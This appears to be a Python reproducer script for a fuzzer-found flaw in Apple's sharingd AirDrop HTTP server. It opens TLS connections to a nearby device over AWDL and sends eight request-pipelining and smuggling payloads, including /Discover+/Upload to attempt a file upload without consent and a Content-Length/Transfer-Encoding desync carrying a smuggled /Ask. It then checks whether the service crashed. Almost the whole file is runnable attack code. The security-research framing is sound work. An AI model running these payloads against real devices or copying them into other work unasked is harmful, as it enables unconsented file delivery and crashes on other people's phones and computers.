#!/usr/bin/env python3
"""
CRASH-004 Reproducer: HTTP Request Smuggling in sharingd AirDrop
================================================================
Tests whether sharingd's internal HTTP server processes pipelined
HTTP requests on a single TLS connection — a potential protocol
bypass vulnerability (CWE-444).

The fuzzer originally found this by concatenating two HTTP requests
in a single TLS write. The first request hit an invalid path (crash
via BUG-001/fatalError), but the real security question is:

  Can an attacker pipeline multiple valid AirDrop requests to bypass
  protocol sequencing (Discover→Ask→Upload) or authentication?

This reproducer tests multiple smuggling strategies:
  S1: Two valid /Discover requests (does server process both?)
  S2: /Discover + /Ask pipelined (skip Discover validation?)
  S3: /Discover + /Upload pipelined (file upload without consent?)
  S4: Original fuzzer payload (/NotExist + /Discover)
  S5: Single /Discover baseline (control)
  S6: Keep-alive with sequential sends (not pipelined)
  S7: Chunked TE smuggling (CL/TE desync)
  S8: Triple pipeline /Discover + /Ask + /Upload

Usage:
  # Test against local sharingd:
  python3 reproduce_crash_004.py --local

  # Test against iPhone over AWDL:
  sudo python3 reproduce_crash_004.py --target fe80::XXXX

  # Run specific strategy:
  sudo python3 reproduce_crash_004.py --target fe80::XXXX --mode single --strategy 1

  # Run all strategies:
  sudo python3 reproduce_crash_004.py --target fe80::XXXX --mode all

Discovered by AirFuzz v18e, crash id_000202.
"""

import argparse
import ctypes
import ctypes.util
import glob
import os
import plistlib
import socket
import ssl
import subprocess
import sys
import time
from datetime import datetime


# ═══════════════════════════════════════════════════════════
# CONSTANTS
# ═══════════════════════════════════════════════════════════
TARGET_PORT = 8770
CRLF = b"\r\n"


def get_awdl_scope_id():
    """Get AWDL interface scope ID."""
    try:
        libc = ctypes.CDLL(ctypes.util.find_library("c"))
        return libc.if_nametoindex(b"awdl0") or 19
    except Exception:
        return 19


def get_awdl_self_ip():
    """Get our own AWDL link-local IPv6 address."""
    try:
        out = subprocess.check_output(["ifconfig", "awdl0"], text=True)
        for line in out.split("\n"):
            if "inet6 fe80" in line:
                return line.strip().split()[1].split("%")[0]
    except Exception:
        pass
    return None


def get_sharingd_pid():
    """Get current sharingd PID."""
    try:
        out = subprocess.check_output(["pgrep", "-x", "sharingd"], text=True).strip()
        return int(out.split("\n")[0]) if out else None
    except Exception:
        return None


def count_ips():
    """Count sharingd .ips crash reports."""
    return len(
        glob.glob(os.path.expanduser("~/Library/Logs/DiagnosticReports/sharingd-*.ips"))
    )


# ═══════════════════════════════════════════════════════════
# PAYLOAD BUILDERS
# ═══════════════════════════════════════════════════════════

def build_discover_plist():
    """Build a valid /Discover plist body."""
    data = {
        "SenderComputerName": "Mac",
        "SenderModelName": "MacBook Pro",
        "SenderID": "486ac2a94ac6",
        "BundleID": "com.apple.finder",
    }
    return plistlib.dumps(data, fmt=plistlib.FMT_BINARY)


def build_ask_plist():
    """Build a plausible /Ask plist body."""
    data = {
        "SenderComputerName": "Mac",
        "SenderModelName": "MacBook Pro",
        "SenderID": "486ac2a94ac6",
        "BundleID": "com.apple.finder",
        "ConvertMediaFormats": False,
        "Files": [
            {
                "FileName": "test.txt",
                "FileType": "public.plain-text",
                "FileSize": 12,
                "FileBomPath": "./test.txt",
                "FileIsDirectory": False,
            }
        ],
    }
    return plistlib.dumps(data, fmt=plistlib.FMT_BINARY)


def build_upload_plist():
    """Build minimal /Upload body (just plist, no CPIO)."""
    data = {
        "SenderComputerName": "Mac",
        "SenderModelName": "MacBook Pro",
        "SenderID": "486ac2a94ac6",
        "BundleID": "com.apple.finder",
    }
    return plistlib.dumps(data, fmt=plistlib.FMT_BINARY)


def build_empty_bplist():
    """Build an empty bplist (from original fuzzer payload)."""
    return bytes.fromhex(
        "62706c6973743030d0"
        "080000000000000101000000000000000100000000000000000000000000000009"
    )


def make_http_request(method, path, body, headers=None, connection="keep-alive"):
    """Build a raw HTTP/1.1 request."""
    if headers is None:
        headers = {}

    req = f"{method} {path} HTTP/1.1\r\n"
    req += f"Content-Length: {len(body)}\r\n"
    req += f"User-Agent: AirDrop/1.0\r\n"
    req += f"Connection: {connection}\r\n"

    for k, v in headers.items():
        req += f"{k}: {v}\r\n"

    req += "\r\n"
    return req.encode() + body


def make_chunked_request(method, path, body, connection="keep-alive"):
    """Build a chunked Transfer-Encoding request."""
    req = f"{method} {path} HTTP/1.1\r\n"
    req += f"Transfer-Encoding: chunked\r\n"
    req += f"User-Agent: AirDrop/1.0\r\n"
    req += f"Connection: {connection}\r\n"
    req += "\r\n"

    # Send body as single chunk
    chunk = f"{len(body):x}\r\n".encode() + body + CRLF
    # Terminating chunk
    chunk += b"0\r\n\r\n"

    return req.encode() + chunk


# ═══════════════════════════════════════════════════════════
# STRATEGIES
# ═══════════════════════════════════════════════════════════

def strategy_1_double_discover():
    """S1: Two valid /Discover requests pipelined in one write."""
    body = build_discover_plist()
    req1 = make_http_request("POST", "/Discover", body, connection="keep-alive")
    req2 = make_http_request("POST", "/Discover", body, connection="close")
    return req1 + req2, "S1: Double /Discover (pipelined)"


def strategy_2_discover_then_ask():
    """S2: /Discover + /Ask pipelined — try to skip Discover validation."""
    body_d = build_discover_plist()
    body_a = build_ask_plist()
    req1 = make_http_request("POST", "/Discover", body_d, connection="keep-alive")
    req2 = make_http_request("POST", "/Ask", body_a, connection="close")
    return req1 + req2, "S2: /Discover + /Ask (pipelined)"


def strategy_3_discover_then_upload():
    """S3: /Discover + /Upload pipelined — attempt file upload without consent."""
    body_d = build_discover_plist()
    body_u = build_upload_plist()
    req1 = make_http_request("POST", "/Discover", body_d, connection="keep-alive")
    req2 = make_http_request("POST", "/Upload", body_u, connection="close")
    return req1 + req2, "S3: /Discover + /Upload (pipelined)"


def strategy_4_original_fuzzer():
    """S4: Original fuzzer payload (/NotExist + /Discover)."""
    body = build_empty_bplist()
    req1 = make_http_request("POST", "/NotExist", body, connection="keep-alive")
    req2 = make_http_request("POST", "/Discover", body, connection="keep-alive")
    return req1 + req2, "S4: /NotExist + /Discover (original fuzzer)"


def strategy_5_baseline():
    """S5: Single /Discover request (control/baseline)."""
    body = build_discover_plist()
    req = make_http_request("POST", "/Discover", body, connection="close")
    return req, "S5: Single /Discover (baseline)"


def strategy_6_keepalive_sequential():
    """S6: Keep-alive with two sequential sends (not pipelined).
    Returns a tuple of (payload1, payload2) for sequential sending."""
    body = build_discover_plist()
    req1 = make_http_request("POST", "/Discover", body, connection="keep-alive")
    req2 = make_http_request("POST", "/Discover", body, connection="close")
    return (req1, req2), "S6: Keep-alive sequential (two sends)"


def strategy_7_cl_te_desync():
    """S7: CL/TE desync — Content-Length + Transfer-Encoding conflict."""
    body = build_discover_plist()
    # Request with both CL and TE headers (desync)
    req = f"POST /Discover HTTP/1.1\r\n"
    req += f"Content-Length: {len(body)}\r\n"
    req += f"Transfer-Encoding: chunked\r\n"
    req += f"User-Agent: AirDrop/1.0\r\n"
    req += f"Connection: keep-alive\r\n"
    req += "\r\n"

    # Build body as chunked (CL says full length, TE says chunked)
    chunk_body = f"{len(body):x}\r\n".encode() + body + CRLF
    chunk_body += b"0\r\n\r\n"

    # Smuggled request after the chunk terminator
    smuggled = make_http_request("POST", "/Ask", build_ask_plist(), connection="close")

    return req.encode() + chunk_body + smuggled, "S7: CL/TE desync (/Discover chunked + smuggled /Ask)"


def strategy_8_triple_pipeline():
    """S8: Three requests pipelined: /Discover + /Ask + /Upload."""
    body_d = build_discover_plist()
    body_a = build_ask_plist()
    body_u = build_upload_plist()
    req1 = make_http_request("POST", "/Discover", body_d, connection="keep-alive")
    req2 = make_http_request("POST", "/Ask", body_a, connection="keep-alive")
    req3 = make_http_request("POST", "/Upload", body_u, connection="close")
    return req1 + req2 + req3, "S8: Triple pipeline /Discover + /Ask + /Upload"


ALL_STRATEGIES = [
    strategy_5_baseline,     # Run baseline first
    strategy_1_double_discover,
    strategy_2_discover_then_ask,
    strategy_3_discover_then_upload,
    strategy_4_original_fuzzer,
    strategy_6_keepalive_sequential,
    strategy_7_cl_te_desync,
    strategy_8_triple_pipeline,
]


# ═══════════════════════════════════════════════════════════
# CONNECTION & SENDING
# ═══════════════════════════════════════════════════════════

def make_tls(target_ip, scope_id, timeout=10):
    """Create TLS connection to sharingd."""
    raw = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
    raw.settimeout(timeout)
    raw.setsockopt(socket.SOL_SOCKET, 0x1104, 1)  # SO_RECV_ANYIF
    raw.connect((target_ip, TARGET_PORT, 0, scope_id))
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    tls = ctx.wrap_socket(raw, server_hostname=None)
    return tls, raw


def send_and_collect(tls, payload, label, sequential_payload=None):
    """Send payload and collect all responses."""
    result = {
        "label": label,
        "sent_bytes": 0,
        "responses": [],
        "error": None,
        "crash": False,
    }

    try:
        if sequential_payload is not None:
            # S6: send first, wait for response, then send second
            payload1, payload2 = payload, sequential_payload
            tls.sendall(payload1)
            result["sent_bytes"] += len(payload1)

            # Read first response
            try:
                resp = tls.recv(8192)
                if resp:
                    result["responses"].append(resp)
            except socket.timeout:
                result["responses"].append(b"<timeout>")

            # Send second
            tls.sendall(payload2)
            result["sent_bytes"] += len(payload2)
        else:
            # Normal: send everything in one write
            tls.sendall(payload)
            result["sent_bytes"] = len(payload)

        # Collect responses (try multiple reads)
        for _ in range(5):
            try:
                resp = tls.recv(8192)
                if resp:
                    result["responses"].append(resp)
                else:
                    break  # Connection closed cleanly
            except socket.timeout:
                break
            except (ConnectionResetError, BrokenPipeError):
                result["crash"] = True
                break
            except ssl.SSLError as e:
                if "EOF" in str(e):
                    break
                result["error"] = str(e)
                break
    except (ConnectionResetError, BrokenPipeError):
        result["crash"] = True
    except ssl.SSLError as e:
        result["error"] = str(e)
    except Exception as e:
        result["error"] = str(e)

    return result


def parse_http_responses(data):
    """Parse concatenated HTTP responses from raw data, handling chunked encoding."""
    responses = []
    remaining = data
    while remaining:
        # Find status line
        if not remaining.startswith(b"HTTP/"):
            # Check if this is chunked body continuation (e.g., "5AF\r\n...")
            if remaining[:10].split(b"\r\n")[0].strip().replace(b";", b"").isalnum():
                # Likely a chunk size line — this is continuation of previous response
                chunk_size_str = remaining.split(b"\r\n")[0].strip()
                try:
                    chunk_size = int(chunk_size_str, 16)
                    if responses:
                        responses[-1]["chunked_body_len"] = chunk_size
                        responses[-1]["body_len"] = chunk_size
                except ValueError:
                    pass
            break

        # Find end of headers
        hdr_end = remaining.find(b"\r\n\r\n")
        if hdr_end < 0:
            responses.append({"raw": remaining, "status": "incomplete"})
            break

        headers_raw = remaining[:hdr_end]
        status_line = headers_raw.split(b"\r\n")[0].decode(errors="replace")

        # Parse headers
        cl = 0
        chunked = False
        for line in headers_raw.split(b"\r\n")[1:]:
            if line.lower().startswith(b"content-length:"):
                try:
                    cl = int(line.split(b":")[1].strip())
                except ValueError:
                    pass
            if line.lower().startswith(b"transfer-encoding:"):
                if b"chunked" in line.lower():
                    chunked = True

        body_start = hdr_end + 4

        if chunked:
            # Read chunked body
            total_body = 0
            pos = body_start
            while pos < len(remaining):
                crlf = remaining.find(b"\r\n", pos)
                if crlf < 0:
                    break
                try:
                    chunk_size = int(remaining[pos:crlf], 16)
                except ValueError:
                    break
                if chunk_size == 0:
                    pos = crlf + 4  # skip 0\r\n\r\n
                    break
                total_body += chunk_size
                pos = crlf + 2 + chunk_size + 2  # skip size\r\n + data + \r\n
            responses.append({
                "status": status_line,
                "body_len": total_body,
                "chunked": True,
            })
            remaining = remaining[pos:]
        else:
            body = remaining[body_start : body_start + cl]
            responses.append({
                "status": status_line,
                "body_len": len(body),
                "content_length": cl,
            })
            remaining = remaining[body_start + cl :]

    return responses


# ═══════════════════════════════════════════════════════════
# TEST RUNNER
# ═══════════════════════════════════════════════════════════

def run_strategy(target_ip, scope_id, strategy_fn, check_crash=True):
    """Run a single smuggling strategy and report results."""
    payload_or_tuple = strategy_fn()
    payload_data, label = payload_or_tuple

    print(f"\n{'='*70}")
    print(f"  {label}")
    print(f"{'='*70}")

    pid_before = get_sharingd_pid() if check_crash else None
    ips_before = count_ips() if check_crash else 0

    sequential_payload = None
    if isinstance(payload_data, tuple):
        payload_main, sequential_payload = payload_data
        total = len(payload_main) + len(sequential_payload)
        print(f"  Payload: {len(payload_main)} + {len(sequential_payload)} bytes (sequential)")
    else:
        payload_main = payload_data
        total = len(payload_main)
        print(f"  Payload: {total} bytes")

    try:
        tls, raw = make_tls(target_ip, scope_id)
        print(f"  TLS: {tls.version()}")
    except Exception as e:
        print(f"  [!] Connection failed: {e}")
        return {"label": label, "error": str(e), "crash": False, "http_response_count": 0}

    result = send_and_collect(tls, payload_main, label, sequential_payload)

    try:
        tls.close()
    except Exception:
        pass
    try:
        raw.close()
    except Exception:
        pass

    # Analyze responses
    print(f"\n  Responses received: {len(result['responses'])}")

    http_response_count = 0
    for i, resp in enumerate(result["responses"]):
        if resp == b"<timeout>":
            print(f"    Response {i+1}: <timeout>")
            continue

        parsed = parse_http_responses(resp)
        for p in parsed:
            http_response_count += 1
            status = p.get("status", "unknown")
            body_len = p.get("body_len", 0)
            print(f"    HTTP Response {http_response_count}: {status} (body: {body_len} bytes)")

        if not parsed:
            print(f"    Response {i+1}: {len(resp)} bytes (non-HTTP): {resp[:100]!r}")

    if result["crash"]:
        print(f"  [!] Connection reset — likely crash")
    if result["error"]:
        print(f"  [!] Error: {result['error']}")

    result["http_response_count"] = http_response_count

    # Check for crash (PID change, new .ips)
    if check_crash:
        time.sleep(2)
        pid_after = get_sharingd_pid()
        ips_after = count_ips()

        if pid_after != pid_before:
            print(f"  [!!!] CRASH: PID {pid_before} -> {pid_after}")
            result["crash"] = True
        else:
            print(f"  PID unchanged ({pid_before})")

        if ips_after > ips_before:
            print(f"  [!!!] {ips_after - ips_before} new .ips report(s)")
            result["new_ips"] = ips_after - ips_before

        result["pid_changed"] = pid_after != pid_before

    # Smuggling assessment
    if "S5" in label:
        print(f"\n  Assessment: BASELINE — expect 1 HTTP response")
    elif http_response_count >= 2:
        print(f"\n  [!!!] SMUGGLING CONFIRMED: Server processed {http_response_count} pipelined requests!")
        print(f"        This means HTTP pipelining/smuggling is possible.")
    elif http_response_count == 1 and not result["crash"]:
        print(f"\n  Assessment: Server processed only 1 request (pipelining rejected or ignored)")
    elif result["crash"]:
        print(f"\n  Assessment: Server crashed — pipelining caused unexpected behavior")
    else:
        print(f"\n  Assessment: No clear response — connection may have been dropped")

    return result


def mode_single(target_ip, scope_id, strategy_num):
    """Run a single strategy."""
    strategies = {
        1: strategy_1_double_discover,
        2: strategy_2_discover_then_ask,
        3: strategy_3_discover_then_upload,
        4: strategy_4_original_fuzzer,
        5: strategy_5_baseline,
        6: strategy_6_keepalive_sequential,
        7: strategy_7_cl_te_desync,
        8: strategy_8_triple_pipeline,
    }

    if strategy_num not in strategies:
        print(f"[!] Unknown strategy {strategy_num}. Valid: 1-8")
        sys.exit(1)

    run_strategy(target_ip, scope_id, strategies[strategy_num])


def mode_all(target_ip, scope_id):
    """Run all strategies sequentially."""
    print("\n" + "=" * 70)
    print("  CRASH-004: HTTP Request Smuggling — Full Test Suite")
    print("=" * 70)

    results = []
    for strat_fn in ALL_STRATEGIES:
        result = run_strategy(target_ip, scope_id, strat_fn)
        results.append(result)
        time.sleep(3)  # Wait between tests for sharingd to stabilize

    # Summary
    print("\n\n" + "=" * 70)
    print("  SUMMARY")
    print("=" * 70)
    print(f"  {'Strategy':<55} {'Responses':>10} {'Crash':>6}")
    print(f"  {'-'*55} {'-'*10} {'-'*6}")
    for r in results:
        resp_count = r.get("http_response_count", 0)
        crash = "YES" if r.get("crash") or r.get("pid_changed") else "no"
        print(f"  {r['label']:<55} {resp_count:>10} {crash:>6}")

    # Verdict
    smuggling_confirmed = any(
        r.get("http_response_count", 0) >= 2
        for r in results
        if "baseline" not in r["label"].lower()
    )

    print()
    if smuggling_confirmed:
        print("  [!!!] HTTP REQUEST SMUGGLING CONFIRMED")
        print("        sharingd processes multiple pipelined HTTP requests")
    else:
        print("  [*] No pipelining/smuggling detected")
        print("      Server appears to process only one request per connection")


# ═══════════════════════════════════════════════════════════
# MAIN
# ═══════════════════════════════════════════════════════════

def main():
    parser = argparse.ArgumentParser(
        description="CRASH-004: HTTP Request Smuggling in sharingd"
    )
    parser.add_argument(
        "--target",
        help="Target IPv6 link-local address (e.g., fe80::1234)",
    )
    parser.add_argument(
        "--local",
        action="store_true",
        help="Test against local sharingd (uses own AWDL address)",
    )
    parser.add_argument(
        "--mode",
        choices=["single", "all"],
        default="all",
        help="Test mode: single strategy or all (default: all)",
    )
    parser.add_argument(
        "--strategy",
        type=int,
        default=5,
        help="Strategy number for --mode single (1-8, default: 5=baseline)",
    )
    args = parser.parse_args()

    if not args.target and not args.local:
        parser.error("Specify --target <ipv6> or --local")

    scope_id = get_awdl_scope_id()

    if args.local:
        target_ip = get_awdl_self_ip()
        if not target_ip:
            print("[!] Cannot detect AWDL self address. Is WiFi/AirDrop active?")
            sys.exit(1)
        print(f"[+] Local mode: targeting self at {target_ip} (awdl0 scope={scope_id})")
    else:
        target_ip = args.target
        print(f"[+] Remote mode: targeting {target_ip} (awdl0 scope={scope_id})")

    # Verify connectivity with baseline
    print(f"[*] Verifying connectivity to [{target_ip}]:{TARGET_PORT}...")
    try:
        tls, raw = make_tls(target_ip, scope_id, timeout=10)
        # Send a basic /Discover to verify
        body = build_discover_plist()
        req = make_http_request("POST", "/Discover", body, connection="close")
        tls.sendall(req)
        try:
            resp = tls.recv(4096)
            if resp and b"200" in resp:
                print(f"[+] Connectivity OK — /Discover returned 200")
            elif resp:
                print(f"[+] Connectivity OK — response: {resp[:100]!r}")
            else:
                print(f"[+] Connectivity OK — TLS handshake succeeded (no HTTP response)")
        except socket.timeout:
            print(f"[+] Connectivity OK — TLS handshake succeeded (read timeout)")
        tls.close()
        raw.close()
    except Exception as e:
        print(f"[!] Connectivity check failed: {e}")
        print(f"    Ensure AirDrop is enabled on the target.")
        sys.exit(1)

    time.sleep(1)

    if args.mode == "single":
        mode_single(target_ip, scope_id, args.strategy)
    else:
        mode_all(target_ip, scope_id)


if __name__ == "__main__":
    main()
